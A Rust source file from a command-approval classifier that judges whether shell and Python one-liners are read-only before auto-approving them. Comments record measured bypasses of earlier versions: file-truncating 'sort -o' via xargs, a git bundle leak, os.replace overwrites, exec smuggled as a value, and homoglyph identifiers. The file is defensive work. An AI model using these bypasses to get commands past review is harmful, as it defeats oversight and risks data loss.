/// `container_is_read_only` answers "may this segment ride an AUTO-APPROVE
/// path?", and there the secret veto is right: a provable read of a private key
/// still belongs in front of the reviewer. This predicate answers a different,
/// narrower question — "does this segment DELETE?" — asked by
/// [`crate::patterns::sweep_delete_kind`]. A read of a credential file is not a
/// delete, and answering "yes, delete" there does not route it to the reviewer:
/// it lands it in `is_catastrophe_card_command`, i.e. a DETERMINISTIC card in
/// EVERY mode whose copy reads "delete every file under a folder". Borrowing the
/// veto would therefore not add safety, it would manufacture a false catastrophe.
/// The secret-read concern is already carried, correctly, by
/// `patterns::secret_path_hint` -> `family_hint` -> the reviewer.
///
/// Everything else is unchanged and still fail-safe: `NotAContainer` and
/// `Unresolvable` are both `false`, the depth bound is `false`, an outer output
/// redirect is `false`, and the inner program is judged by the SAME predicates
/// the outer command is judged by.
pub(crate) fn container_program_is_read_only(segment: &str) -> bool {
    if !recursion_enabled() {
        return false;
    }
    // A REDIRECT ON THE OUTER SEGMENT IS A WRITE, whatever the payload does.
    // `bash -c 'cat a' > /etc/hosts` reads inside the container and clobbers a
    // system file outside it. Every current caller happens to test redirects
    // before reaching here, so this is belt-and-braces — but a predicate that
    // documents itself as "provably read-only" must not answer true for that
    // command, because the next caller will believe the documentation.
    if crate::classifier::command_rules::has_output_redirect(segment) {
        return false;
    }
    let Some(_guard) = DepthGuard::enter() else {
        return false; // depth bound reached — unknown, never safe
    };
    match container_payload(segment) {
        ContainerPayload::NotAContainer | ContainerPayload::Unresolvable => false,
        // The inner shell program is judged by the SAME pipeline predicate the
        // outer command is judged by, so nothing is admitted inside a container
        // that would not be admitted outside one.
        ContainerPayload::Shell(program) => is_read_only_pipeline(&program),
        ContainerPayload::Python(program) => python_program_is_read_only(&program),
        ContainerPayload::PlistBuddy(script) => plistbuddy_script_is_read_only(&script),
        ContainerPayload::Sql(sql) => sql_script_is_read_only(&sql),
    }
}

/// Verbs that have NO write form at all, in any spelling.
///
/// ── WHY A SECOND, SMALLER LIST (review round 2) ─────────────────
///
/// `is_read_only_pipeline` decides AUTO-APPROVE. The catastrophe FLOOR
/// (`patterns::sweep_delete_kind`) used to decide independently, by verb name.
/// The first cut of this fix made the floor delegate to
/// `container_program_is_read_only` — i.e. to `is_read_only_pipeline` — so the
/// floor and the verdict became ONE CORRELATED CHECK, and every pre-existing
/// hole in that predicate became an auto-approve with no floor behind it.
/// Measured: `… | xargs -I{} sh -c 'git repack -a -d'`, `'git maintenance run'`,
/// `'git sparse-checkout set docs'`, `'git update-index --force-remove {}'`,
/// `'git bundle create /tmp/leak.bundle --all'`, `'git lfs prune'`,
/// `'git bisect reset'`, `'git symbolic-ref HEAD refs/heads/evil'` and
/// `'sysctl -w kern.maxfiles=1'` all went NeedsJudgement -> AutoApprove, because
/// `SEGMENT_DISQUALIFIER`'s git write-subcommand list did not name them.
///
/// So the floor requires BOTH checks and they are INDEPENDENT:
///   * `container_program_is_read_only` — catches redirects, substitutions and
///     the disqualifier table (things a verb list cannot see);
///   * `container_program_is_hard_read` — this list, which is an ALLOWLIST of
///     verbs with no write form, so a gap in the disqualifier table cannot
///     reach the floor.
/// ── THE ADMISSION RULE, AND THE ROUND-3 CORRECTION ──────────────────────────
///
/// A verb belongs here only if it has NO write form and NO exec form, in any
/// spelling, on GNU or BSD. The first cut of this list was written to that
/// standard and FAILED it six times over: an independent review measured
/// `… | xargs -I{} sh -c 'sort -o {} /dev/null'` — which TRUNCATES every file a
/// recursive search matched — going NeedsJudgement/catastrophe -> AutoApprove in
/// BOTH modes. `SEGMENT_DISQUALIFIER` had no `sort -o` row either, so both
/// conjuncts of the floor returned true: the correlated failure B2 exists to
/// prevent, moved one list to the left. The false card this PR set out to delete
/// said "delete every file under a folder"; that entry turned the fiction into a
/// silently-approved fact.
///
/// EVERY REMAINING ENTRY WAS RE-AUDITED ONE BY ONE against three questions —
/// does it take an output-FILE option, can it write via a positional operand,
/// can it execute anything — and the audit is recorded in the PR. What was
/// REMOVED and why (the failure mode of dropping one is an over-card in a narrow
/// nested-shell shape; the failure mode of keeping one wrongly is a silent
/// write, so anything not positively verifiable is out):
///   * `sort`     — `-o FILE` / `--output=FILE` truncates and overwrites FILE
///   * `uniq`     — `uniq <in> <out>`: the second positional operand IS a write
///   * `file`     — `-C` (with `-m`) compiles and writes a magic file
///   * `date`     — `-s` / `--set`, and the BSD bare-operand form, set the clock
///   * `hostname` — `hostname <name>` sets the system hostname
///   * `arch`     — macOS `arch [-arch x] <command>` EXECUTES an arbitrary command
///   * `lsof`     — `-D u|b <path>` builds/updates a device cache FILE
///   * `rg`       — `--pre` / `--pre-glob` / `--hostname-bin` run an arbitrary
///                  preprocessor program per file (an exec form, not a write)
///   * `ag`       — could not be positively verified against its full option set,
///                  and unverified is not admitted
/// `less`/`more` are absent for the same reason (`!cmd` shells out), as are
/// `git`, `sed`, `find`, `sysctl`, `journalctl`, `dmesg`, `defaults`, `plutil`,
/// `launchctl`, `sqlite3`, `xargs`, `env` and every interpreter.
///
/// The narrow write/exec FORMS of the removed verbs are ALSO vetoed on the
/// verdict path by `command_rules::dual_use_read_verb_write_form`, because
/// several of them (`file -C -m`, `date -s`, `hostname <name>`) auto-approve BARE
/// on main too. The two mechanisms are deliberately separate: this list is an
/// allowlist whose misses are over-cards, that one is a denylist whose misses
/// are caught here.
const HARD_READ_VERBS: &[&str] = &[
    "grep", "egrep", "fgrep",
    "cat", "head", "tail", "nl",
    "ls", "stat", "du", "df", "wc",
    "ps", "pgrep", "uptime",
    "sha256sum", "shasum", "md5sum", "cksum",
    "cut", "tr", "column", "comm", "join", "paste", "fold", "rev",
    "echo", "printf", "basename", "dirname", "pwd", "realpath", "readlink",
    "which", "whoami", "id", "uname",
    "true", "false", "test", ":", "[",
];

/// TRUE only when this segment is a container whose inline program is a HARD
/// read: every top-level segment of it leads with a [`HARD_READ_VERBS`] verb
/// (shell payloads), or the payload's own independent allowlist accepts it
/// (Python / SQL / PlistBuddy — none of which route through
/// `is_read_only_pipeline`, so they are already independent of the verdict path).
///
/// The leading verb is read RAW, with NO wrapper resolution: `sudo cat x`
/// resolves to `cat` and must not be admitted, and a wrapper is not on this list.
pub(crate) fn container_program_is_hard_read(segment: &str) -> bool {
    if !recursion_enabled() {
        return false;
    }
    let Some(_guard) = DepthGuard::enter() else {
        return false;
    };
    match container_payload(segment) {
        ContainerPayload::NotAContainer | ContainerPayload::Unresolvable => false,
        ContainerPayload::Shell(program) => {
            let segments = super::command_rules::split_shell_segments(&program);
            !segments.is_empty()
                && segments.iter().all(|s| {
                    let head = shell_verb(
                        &shell_tokens(s.trim()).into_iter().next().unwrap_or_default(),
                    );
                    HARD_READ_VERBS.contains(&head.as_str())
                })
        }
        ContainerPayload::Python(program) => python_program_is_read_only(&program),
        ContainerPayload::PlistBuddy(script) => plistbuddy_script_is_read_only(&script),
        ContainerPayload::Sql(sql) => sql_script_is_read_only(&sql),
    }
}

// ── PYTHON: a conservative read-only allowlist ───────────────────────────────
//
// The question this answers is narrow: "can this program change anything?" It is
// answered by an ALLOWLIST over the three positions where a Python program names
// something it can DO:
//
//   * an ATTRIBUTE   (`f.write`, `os.remove`, `p.unlink`)  → READ_ATTRS
//   * a CALL TARGET  (`open(…)`, `exec(…)`, `__import__(…)`) → READ_CALLS
//   * an IMPORT      (`import shutil`, `from os import remove`) → READ_MODULES
//
// Plain variable names are unrestricted, because they are the one position that
// cannot name a capability. Everything else is allowlisted, so an API this file
// has never heard of is a REJECT (→ the card the customer gets today), not an
// approval.

/// Attribute names a read-only program may use after a `.`.
///
/// ── THE RULE FOR ADDING TO THIS LIST (learned the hard way, pre-merge) ──────
///
/// Attributes are matched by NAME with NO RECEIVER. `x.foo` and `os.foo` are the
/// same entry. So an attribute may only go on this list if it is read-only on
/// EVERY type in the standard library that has it, not merely on the type you
/// had in mind.
///
/// `replace` was on this list for `str.replace`, and `os.replace(src, dst)`
/// renames one path over another — so `python3 -c "import os;
/// os.replace('/tmp/x', '<any file>')"` classified as a read-only pipeline and
/// auto-approved an arbitrary overwrite in every mode. One string method
/// shadowed a filesystem write API and the whole allowlist fell with it. It is
/// removed; `str.replace` is a small loss and `.format` / f-strings cover it.
///
/// Before adding a name, grep it as `os.<name>`, `shutil.<name>`,
/// `pathlib.Path.<name>` and `sys.<name>`. If any of those writes, it does not
/// belong here.
const READ_ATTRS: &[&str] = &[
    // json / plistlib / csv readers
    "load", "loads", "dumps", "reader", "DictReader",
    // file objects — READ side only. `write`, `writelines`, `truncate`, `flush`,
    // `seek`(harmless but unlisted) are deliberately absent.
    "read", "readline", "readlines", "close", "name", "closed",
    // sys
    "argv", "stdin", "stdout", "stderr", "version", "version_info", "platform",
    "path", "maxsize", "executable", "byteorder",
    // os — READ side only. `remove`, `unlink`, `rmdir`, `makedirs`, `system`,
    // `popen`, `rename`, `replace`, `chmod`, `chown`, `symlink`, `link`, `open`,
    // `write`, `truncate`, `execv*`, `spawn*`, `fork`, `kill` are all absent.
    "environ", "getcwd", "listdir", "getenv", "sep", "linesep", "curdir", "pardir",
    "uname", "cpu_count", "getpid", "getppid", "st_mode", "st_size", "st_mtime",
    "st_uid", "st_gid", "st_ino", "st_nlink", "st_ctime", "st_atime",
    // os.path (read-only by construction)
    "join", "exists", "isfile", "isdir", "islink", "basename", "dirname", "abspath",
    "expanduser", "expandvars", "realpath", "normpath", "splitext", "getsize",
    "getmtime", "relpath", "commonprefix", "isabs", "samefile", "split",
    // str / bytes / list / dict / set — pure value methods
    "strip", "lstrip", "rstrip", "splitlines", "startswith", "endswith", "lower",
    "upper", "title", "capitalize", "format", "encode", "decode", "count",
    "index", "find", "rfind", "rsplit", "partition", "rpartition", "zfill", "ljust",
    "rjust", "center", "casefold", "swapcase", "isdigit", "isalpha", "isalnum",
    "isspace", "islower", "isupper", "hex", "removeprefix", "removesuffix",
    "keys", "values", "items", "get", "copy", "sort", "reverse", "union",
    "intersection", "difference", "issubset", "issuperset", "symmetric_difference",
    "total_seconds", "isoformat", "strftime", "date", "time", "year", "month", "day",
    "hour", "minute", "second", "microsecond", "days", "seconds", "utcnow", "now",
    "fromtimestamp", "fromisoformat", "utcfromtimestamp", "timestamp",
    // re
    "match", "search", "findall", "finditer", "sub", "compile", "group", "groups",
    "groupdict", "span", "start", "end", "escape", "fullmatch",
    // itertools / collections / hashlib (digest side)
    "Counter", "defaultdict", "OrderedDict", "namedtuple", "deque", "most_common",
    "chain", "islice", "groupby", "sha256", "sha1", "md5", "hexdigest", "digest",
    "b64encode", "b64decode", "update",
    // math / statistics
    "floor", "ceil", "sqrt", "log", "log2", "log10", "pi", "e", "mean", "median",
    "stdev", "isnan", "isinf",
    // gzip / zlib / bz2 / lzma — the in-memory side. Every FILE-opening name in
    // those modules (`open`, `GzipFile`, `BZ2File`, `LZMAFile`, `FileIO`) is
    // deliberately absent, which is what keeps the modules themselves safe to
    // import. `compress`/`decompress` allocate a buffer and return it.
    "decompress", "compress",
    // In-memory container mutation, alongside the `sort` / `reverse` / `update`
    // that were already here. Changing a Python list is not changing the world;
    // no stdlib `.append` reaches the filesystem or the network.
    "append",
];

/// Attributes admitted ONLY for a program whose sqlite3 use is proven read-only
/// — see [`python_sqlite_usage_is_read_only`], which is what conditions them.
///
/// None of these may go in [`READ_ATTRS`]. `connect` is `socket.connect` on the
/// wrong receiver and, on the right one, `sqlite3.connect('x.db')` CREATES a
/// writable database. `execute` runs whatever SQL it is handed. The names are
/// only safe alongside the proof that, in THIS program, every `connect` is
/// `sqlite3.connect` of a `file:…?mode=ro` URI and every `execute` is a literal
/// read-only statement.
const SQLITE_READ_ATTRS: &[&str] = &[
    "connect", "cursor", "execute", "fetchall", "fetchone", "fetchmany", "description",
];

/// Call targets (builtins) a read-only program may invoke by bare name.
///
/// `exec`, `eval`, `compile`, `__import__`, `getattr`, `setattr`, `delattr`,
/// `vars`, `globals`, `locals`, `input`, `breakpoint`, `memoryview` and `help`
/// are deliberately absent: each is a way to reach a capability without ever
/// naming it, which is exactly what this allowlist exists to prevent.
const READ_CALLS: &[&str] = &[
    "print", "open", "len", "str", "int", "float", "bool", "list", "dict", "set",
    "tuple", "sorted", "reversed", "sum", "min", "max", "abs", "round", "range",
    "enumerate", "zip", "map", "filter", "any", "all", "repr", "type", "isinstance",
    "hasattr", "bytes", "bytearray", "chr", "ord", "hex", "oct", "bin", "divmod",
    "frozenset", "iter", "next", "format", "id", "hash", "slice", "pow",
];

/// Modules a read-only program may import. Anything that can touch the world
/// (`os` beyond its read attributes is still fine because ATTRIBUTES are checked
/// separately; `shutil`, `subprocess`, `socket`, `urllib`, `requests`, `ctypes`,
/// `pickle`, `tempfile`, `pathlib`, `shlex`, `signal`, `multiprocessing`
/// are not listed at all).
///
/// `sqlite3` is NOT here: it is admitted only for a program whose every use of
/// it is PROVEN read-only — see [`python_sqlite_usage_is_read_only`].
///
/// THE COMPRESSION MODULES (`gzip`, `zlib`, `bz2`, `lzma`, and `io`) were added for the owner's
/// crash-report surveys, and they are safe for one reason that is worth stating: their WRITE surface
/// is reached through names this scanner already refuses. `gzip.open` / `lzma.open` / `io.open`
/// present as the attribute `open`, which is not in [`READ_ATTRS`]; `gzip.GzipFile`, `bz2.BZ2File`,
/// `lzma.LZMAFile` and `io.FileIO` likewise. What is left — `decompress`, `compress`, `crc32`,
/// `BytesIO`, `StringIO` — computes over bytes in memory and touches nothing.
const READ_MODULES: &[&str] = &[
    "json", "sys", "os", "re", "math", "statistics", "datetime", "time", "collections",
    "itertools", "functools", "operator", "string", "textwrap", "base64", "hashlib",
    "gzip", "zlib", "bz2", "lzma", "io",
    "csv", "plistlib", "difflib", "unicodedata", "decimal", "fractions", "random",
    "uuid", "glob", "fnmatch", "copy", "pprint", "typing", "dataclasses", "enum",
    // submodule leaves that appear after a `.` in `import os.path` / `from os.path`
    "path",
];

/// The mode strings `open()` may be given. Only read modes; a `+`, `w`, `a` or `x`
/// anywhere makes the call a write.
static READ_MODE_LITERAL: Lazy<Regex> =
    Lazy::new(|| Regex::new(r#"^['"][rbtU]*['"]$"#).unwrap());

/// `open()` keywords that cannot make the returned handle writable. `mode=` is
/// handled separately (it must name a read mode); anything not listed here and
/// not a read-mode literal makes the call unprovable.
const OPEN_HARMLESS_KWARGS: &[&str] = &[
    "encoding=", "errors=", "newline=", "buffering=", "closefd=", "file=",
];

/// Split an argument list on TOP-LEVEL commas (depth 0 only), so a comma inside
/// a nested call or literal does not split an argument in half.
fn split_top_level_args(s: &str) -> Vec<String> {
    let mut out = Vec::new();
    let mut depth = 0i32;
    let mut cur = String::new();
    for c in s.chars() {
        match c {
            '(' | '[' | '{' => {
                depth += 1;
                cur.push(c);
            }
            ')' | ']' | '}' => {
                depth -= 1;
                cur.push(c);
            }
            ',' if depth == 0 => out.push(std::mem::take(&mut cur)),
            _ => cur.push(c),
        }
    }
    out.push(cur);
    out
}

/// Names that may be used as a VALUE (passed to `map`, stored in a dict, given as
/// a `key=`) without naming a capability.
///
/// This is [`READ_CALLS`] MINUS `open`, plus the builtin exception types a real
/// one-liner catches. `open` is excluded because as a VALUE it escapes the
/// mode check entirely: `list(map(open, ['<path>'], ['w']))` truncates the file
/// and never passes through `open_calls_are_read_mode`.
const SAFE_VALUE_NAMES: &[&str] = &[
    "print", "len", "str", "int", "float", "bool", "list", "dict", "set",
    "tuple", "sorted", "reversed", "sum", "min", "max", "abs", "round", "range",
    "enumerate", "zip", "map", "filter", "any", "all", "repr", "type", "isinstance",
    "hasattr", "bytes", "bytearray", "chr", "ord", "hex", "oct", "bin", "divmod",
    "frozenset", "iter", "next", "format", "id", "hash", "slice", "pow",
    // builtin exception types — named in `except …` / `raise …`, never a capability
    "Exception", "BaseException", "ValueError", "TypeError", "KeyError", "IndexError",
    "OSError", "IOError", "FileNotFoundError", "NotADirectoryError", "IsADirectoryError",
    "PermissionError", "AttributeError", "RuntimeError", "NameError", "StopIteration",
    "ZeroDivisionError", "ArithmeticError", "LookupError", "UnicodeDecodeError",
    "UnicodeEncodeError", "JSONDecodeError", "AssertionError", "NotImplementedError",
    "Ellipsis", "NotImplemented",
];

/// Names that are NEVER acceptable in value position, whatever else the program
/// does — a belt over the braces of [`SAFE_VALUE_NAMES`] + the bound-name set.
///
/// WHY BOTH. The bound-name set clears a name the program itself defines, and
/// Python's comprehension scoping means `[0 for exec in []]` binds `exec` in the
/// COMPREHENSION's scope while module-level `exec` stays the builtin. A textual
/// binding scan cannot model that, so a shadow-then-use trick could otherwise
/// launder the builtin back in. These names can never be laundered.
const NEVER_A_VALUE: &[&str] = &[
    "exec", "eval", "compile", "open", "input", "breakpoint", "getattr", "setattr",
    "delattr", "globals", "locals", "vars", "help", "memoryview", "exit", "quit",
    "license", "credits", "copyright", "reload", "super", "object", "classmethod",
    "staticmethod", "property",
];

/// Keywords and constants that are not capabilities.
const PY_KEYWORDS: &[&str] = &[
    "and", "as", "assert", "async", "await", "break", "class", "continue", "def",
    "del", "elif", "else", "except", "finally", "for", "from", "global", "if",
    "import", "in", "is", "lambda", "nonlocal", "not", "or", "pass", "raise",
    "return", "try", "while", "with", "yield", "None", "True", "False", "self",
];

/// Is this Python program provably incapable of changing anything?
///
/// Returns FALSE for anything it does not fully understand — an unknown
/// attribute, an unknown builtin call, an unknown import, an unbalanced quote, a
/// call on a non-name, an `open()` in a write mode. False means "keep the current
/// behaviour", which is a card.
pub(crate) fn python_program_is_read_only(program: &str) -> bool {
    let Some(code) = blank_python_strings(program) else {
        return false; // unterminated literal — cannot be read reliably
    };

    // A CALL ON A NON-NAME (`d['k'](x)`, `(f)(x)`, `{...}[k]()`) reaches a callable
    // the name-based checks never see. Rare in a one-liner, and cheap to refuse.
    //
    // WHITESPACE IS NOT A DEFENCE. The first cut was a literal `contains("](")`
    // substring test, while `scan_identifiers` skips spaces and tabs before
    // deciding what a call is. The two disagreed, so `d['k']('x','w')` was refused
    // and `d['k'] ('x','w')` — one space — was cleared and executed. The guard and
    // the scanner must share one definition of "followed by a call".
    if closer_followed_by_call(&code) {
        return false;
    }
    // A dunder anywhere is an escape route out of the allowlist
    // (`().__class__.__base__.__subclasses__()`), and no honest one-liner needs one.
    if code.contains("__") {
        return false;
    }

    let blanked_chars: Vec<char> = code.chars().collect();
    let original_chars: Vec<char> = program.chars().collect();
    if blanked_chars.len() != original_chars.len() {
        // The blanking invariant broke, so the two views no longer share offsets
        // and the mode check cannot be trusted. Unknown is never safe.
        return false;
    }
    if !open_calls_are_read_mode(&blanked_chars, &original_chars) {
        return false;
    }

    // A PROVEN read-only sqlite3 use admits the sqlite vocabulary, and nothing
    // else does. See the block comment above `sqlite_uri_is_read_only`: the proof
    // quantifies over EVERY `connect` and EVERY `execute` in the program, so one
    // unproven call site leaves the whole program on today's behaviour.
    let sqlite_ok = python_sqlite_usage_is_read_only(&blanked_chars, &original_chars);

    // `expecting_module` is set by the `import`/`from` keywords and stays set
    // while the names keep being joined by `,` or `.` — the module LIST, and
    // nothing after it. Judging "every plain name in a statement that starts with
    // `import`" instead would reject `import json; d=json.load(open(p))` on the
    // variable `d`, which is not a capability and never was.
    let idents = scan_identifiers(&code);
    // ── PYTHON NORMALISES IDENTIFIERS; THIS SCANNER COMPARES BYTES ──────────
    //
    // PEP 3131: every identifier is NFKC-normalised while parsing. So
    // `𝚎𝚡𝚎𝚌` (U+1D68E U+1D6A1 U+1D68E U+1D68C) IS `exec` to the interpreter
    // and is a different string to every table in this file — it is not in
    // `READ_CALLS`, and, the part that bites, it is not in `NEVER_A_VALUE`
    // either. The belt that stops `[0 for exec in []]; exec(…)` laundering the
    // builtin back into call position is a MEMBERSHIP TEST, and a homoglyph
    // walks straight past it while binding the same name Python will resolve to
    // the real builtin.
    //
    // Measured on this branch before this guard existed: both
    // `python3 -c 'def _(𝚎𝚡𝚎𝚌): pass<newline>𝚎𝚡𝚎𝚌("…")'` and
    // `python3 -c '[0 for 𝚘𝚙𝚎𝚗 in []]; 𝚘𝚙𝚎𝚗("/etc/zzz","w")'` classified
    // **T1, "read-only pipeline in trusted workspace"** — arbitrary code and an
    // arbitrary overwrite, auto-approved with no card and no reviewer. Both were
    // refused on `main`, which had no bound-name arm in call position and no
    // parameter-slot binding; this file's own widening is what made them
    // reachable, so the guard belongs with the widening.
    //
    // NFKC-normalising here would mean carrying a Unicode table to answer a
    // question no honest one-liner asks. A name this scanner cannot compare is a
    // name it does not understand, and unknown is a card. String CONTENT is
    // already blanked, so a path or a message in any script is unaffected; this
    // only ever sees names.
    if idents
        .iter()
        .any(|t| !t.name.chars().all(|c| c.is_ascii_alphanumeric() || c == '_'))
    {
        return false;
    }
    // EVERY POSITION IS JUDGED, NOT ONLY CALL POSITION.
    //
    // THE DEFECT this closes, found by execution at `f0c219b`: the scanner decided
    // "is this a capability?" from the character AFTER the name, so a capability
    // passed as a VALUE was invisible. `exec` in `list(map(exec, ['import os;
    // os.system("id")']))`, `exec` in `sorted(x, key=exec)`, `open` in
    // `{'k': open}` are all `IdentRole::Plain`, and Plain was checked ONLY when it
    // sat in an import's module list. Every one of those ran arbitrary code at T1
    // with the reason string "read-only command in trusted workspace" — no card,
    // no reviewer. A name allowlist that inspects call position only cannot be
    // sound for a language with first-class functions.
    //
    // THE RULE NOW: a bare name in value position must be one the program itself
    // BOUND (assigned, imported, a loop/`as`/`lambda`/`def` target), a Python
    // keyword, or on the short `SAFE_VALUE_NAMES` list — and never one of
    // `NEVER_A_VALUE`. Everything else is unknown, and unknown is a card.
    let mut bound = bound_names(&idents);
    bound.extend(tuple_assignment_targets(&blanked_chars));
    for tok in &idents {
        match tok.role {
            IdentRole::Attribute => {
                let name = tok.name.as_str();
                if READ_ATTRS.contains(&name) {
                    continue;
                }
                if sqlite_ok && SQLITE_READ_ATTRS.contains(&name) {
                    continue;
                }
                return false;
            }
            // The name in `def walk(…)` / `class Box(…)` — a left-hand side. It
            // references nothing, so it names no capability; everything the
            // definition DOES is in its body, and the body is scanned like any
            // other code by the very same loop.
            IdentRole::Definition => continue,
            IdentRole::Call => {
                let name = tok.name.as_str();
                if READ_CALLS.contains(&name) || PY_KEYWORDS.contains(&name) {
                    continue;
                }
                // A PROGRAM MAY CALL ITS OWN FUNCTION. Before this, call position was judged against `READ_CALLS`
                // alone, so ANY one-liner that defined and called a helper was unprovable — and "unprovable" is read
                // by `patterns::sweep_delete_kind` as "destroys", which fabricated the live card `a real ask`:
                // `git show <ref>:<file> | python3 -c "<a JSON printer with a recursive walk()>"` was carded as
                // "delete every file under a folder".
                //
                // THE BELT COMES FIRST, and its order is load-bearing. Bindings are
                // found textually, and Python's comprehension scoping means
                // `[0 for exec in []]` binds `exec` in the comprehension's scope
                // while module-level `exec` stays the builtin — so a shadow-then-use
                // trick could otherwise launder the builtin back into call position.
                // `NEVER_A_VALUE` is therefore consulted BEFORE the bound set, the
                // same ordering the `Plain` arm below already uses.
                //
                // Nothing else is admitted: a call to a name this program never
                // bound is still unknown, and unknown is still a card. And a bound
                // name can only ever have been bound BY code that this loop already
                // judged — `f = os.system` dies on the attribute, `f = getattr(os,…)`
                // dies on the call, `f = open` dies on the value.
                if NEVER_A_VALUE.contains(&name) {
                    return false;
                }
                if bound.contains(name) {
                    continue;
                }
                return false;
            }
            IdentRole::Plain => {
                let name = tok.name.as_str();
                if tok.in_module_position {
                    if !READ_MODULES.contains(&name)
                        && !PY_KEYWORDS.contains(&name)
                        && !(sqlite_ok && name == "sqlite3")
                    {
                        return false;
                    }
                    continue;
                }
                if PY_KEYWORDS.contains(&name) {
                    continue;
                }
                // A keyword-argument NAME (`key=`, `file=`, `indent=`) and an
                // assignment TARGET name nothing; they are the left-hand side, not
                // a reference. `key=exec` clears `key` and still judges `exec`.
                if tok.is_name_position {
                    continue;
                }
                if NEVER_A_VALUE.contains(&name) {
                    return false;
                }
                // A MODULE name is safe in value position even when the import is
                // not visible in this fragment (`d=json.load(…)`): a module is not
                // callable, and everything reached THROUGH it is judged as an
                // attribute against `READ_ATTRS`.
                if bound.contains(name)
                    || SAFE_VALUE_NAMES.contains(&name)
                    || READ_MODULES.contains(&name)
                {
                    continue;
                }
                return false;
            }
        }
    }
    true
}

// ── PROVING A PYTHON SQLITE READ ────────────────────────────────
//
// WHAT THIS BUYS. Eight of the owner's cards in one hour were `ssh <his own server> "python3 -c
// '<open diag.db read-only, SELECT, print>'"`, three of which said "read-only" in their own headline.
// They carded because `remote_mutation_reason` could not PROVE the payload was a read, and its
// fallback is the interpreter's NAME — `python3` is a `WRITE_LEADING_VERB` — so an UNPROVEN payload
// was reported as a POSITIVE finding of mutation and took the SSH-1 floor: a deterministic card in
// every mode, reviewer approval ignored. (All eight carried "Reviewer(s) approved: claude" and carded
// anyway.)
//
// WHERE THE LINE IS DRAWN, and it is drawn at PROOF, not at plausibility:
//
//   * the connection must be opened by `sqlite3.connect` — on the module, by
//     name, never on a variable — and its first argument must be a literal
//     `file:…?mode=ro` URI with `uri=True`. SQLite then refuses every write at
//     the engine, so the proof does not depend on reading the SQL correctly.
//   * every `execute` must still be a literal statement that
//     `sql_script_is_read_only` clears. Belt AND braces, because `ATTACH
//     DATABASE` opens a SECOND database that `mode=ro` says nothing about.
//   * a plain `sqlite3.connect('x.db')` is NOT proven: that spelling creates the
//     file if it is missing and opens it writable. It keeps the behaviour it has
//     today.
//
// The vocabulary this admits ([`SQLITE_READ_ATTRS`]) is admitted for the WHOLE
// program, which is sound only because the proof quantifies over every call
// site: one `sock.connect(...)` or one non-literal `execute(q)` anywhere and the
// whole program falls back to unproven.

/// A `file:…` URI that opens SQLite STRICTLY read-only.
///
/// The `mode` query parameter must be present and must be `ro`. `rw`, `rwc` and
/// `memory` are all excluded; so is a URI with no `mode` at all, which defaults
/// to read-WRITE. Matched against the literal's CONTENT, after the quotes.
fn sqlite_uri_is_read_only(literal: &str) -> bool {
    let Some((scheme_and_path, query)) = literal.split_once('?') else {
        return false;
    };
    if !scheme_and_path.starts_with("file:") {
        return false;
    }
    let mut saw_ro = false;
    for param in query.split('&') {
        let Some((k, v)) = param.split_once('=') else {
            continue;
        };
        if k.trim() != "mode" {
            continue;
        }
        // A LATER `mode=` WINS IN SQLITE, and a second one that is not `ro`
        // must therefore refuse rather than be ignored.
        if v.trim() != "ro" {
            return false;
        }
        saw_ro = true;
    }
    saw_ro
}

/// Every occurrence of `name` in CALL position, as
/// `(name_start, open_paren, close_paren)` over the BLANKED view.
///
/// `None` means the program could not be read — an unbalanced argument list, or
/// argument unpacking (`f(*a)`), whose arguments live in a data structure this
/// scanner does not evaluate. Every caller treats `None` as "not proven".
fn call_sites(name: &str, blanked: &[char]) -> Option<Vec<(usize, usize, usize)>> {
    let needle: Vec<char> = name.chars().collect();
    let mut out = Vec::new();
    let mut start = 0usize;
    while start + needle.len() <= blanked.len() {
        if blanked[start..start + needle.len()] != needle[..] {
            start += 1;
            continue;
        }
        // Must be the WHOLE identifier, and not the tail of a longer one.
        let prev = if start == 0 { ' ' } else { blanked[start - 1] };
        let after_name = start + needle.len();
        let next_char = blanked.get(after_name).copied().unwrap_or(' ');
        if prev.is_alphanumeric() || prev == '_' || next_char.is_alphanumeric() || next_char == '_'
        {
            start += 1;
            continue;
        }
        let Some(paren) = paren_after_whitespace(blanked, after_name) else {
            start = after_name;
            continue;
        };
        let mut depth = 0i32;
        let mut j = paren;
        let mut end: Option<usize> = None;
        while j < blanked.len() {
            match blanked[j] {
                '(' | '[' | '{' => depth += 1,
                ')' | ']' | '}' => {
                    depth -= 1;
                    if depth == 0 {
                        end = Some(j);
                        break;
                    }
                }
                '*' if depth == 1 => return None, // `f(*args)` — unreadable
                _ => {}
            }
            j += 1;
        }
        let end = end?; // unbalanced — unreadable
        out.push((start, paren, end));
        start = end + 1;
    }
    Some(out)
}

/// The identifier immediately before the `.` that precedes `name_start`, if the
/// name is an attribute access. `None` when it is a bare name or the receiver is
/// not a plain identifier (`f().connect`, `d['k'].connect`).
fn attribute_receiver(blanked: &[char], name_start: usize) -> Option<String> {
    let mut p = name_start;
    while p > 0 && (blanked[p - 1] == ' ' || blanked[p - 1] == '\t') {
        p -= 1;
    }
    if p == 0 || blanked[p - 1] != '.' {
        return None;
    }
    p -= 1; // the '.'
    while p > 0 && (blanked[p - 1] == ' ' || blanked[p - 1] == '\t') {
        p -= 1;
    }
    let end = p;
    while p > 0 && (blanked[p - 1].is_alphanumeric() || blanked[p - 1] == '_') {
        p -= 1;
    }
    (p < end).then(|| blanked[p..end].iter().collect())
}

/// The CONTENT of `text` when `text` is exactly ONE string literal, proven by the
/// blanked view: same quote at both ends, and every character strictly between
/// them blanked to a space. Returns `None` for a variable, an expression, an
/// f-string, or a concatenation — none of which this scanner can evaluate.
fn sole_string_literal(
    blanked: &[char],
    original: &[char],
    span_start: usize,
    span_end: usize,
) -> Option<String> {
    let mut a = span_start;
    let mut b = span_end;
    while a < b && original[a].is_whitespace() {
        a += 1;
    }
    while b > a && original[b - 1].is_whitespace() {
        b -= 1;
    }
    if b <= a + 1 {
        return None;
    }
    let q = original[a];
    if (q != '\'' && q != '"') || original[b - 1] != q {
        return None;
    }
    // `blank_python_strings` emits one space per content character, so an
    // interior that is entirely spaces in the blanked view proves this is a
    // single literal rather than `'a' + x + 'b'` or an f-string.
    if !blanked[a + 1..b - 1].iter().all(|c| *c == ' ') {
        return None;
    }
    Some(original[a + 1..b - 1].iter().collect())
}

/// Is EVERY use of sqlite3 in this program provably read-only?
///
/// `false` is the answer for anything unproven, and `false` means "keep the
/// behaviour this program has today", which is a card. See the block comment
/// above for the argument.
fn python_sqlite_usage_is_read_only(blanked: &[char], original: &[char]) -> bool {
    let Some(connects) = call_sites("connect", blanked) else {
        return false;
    };
    if connects.is_empty() {
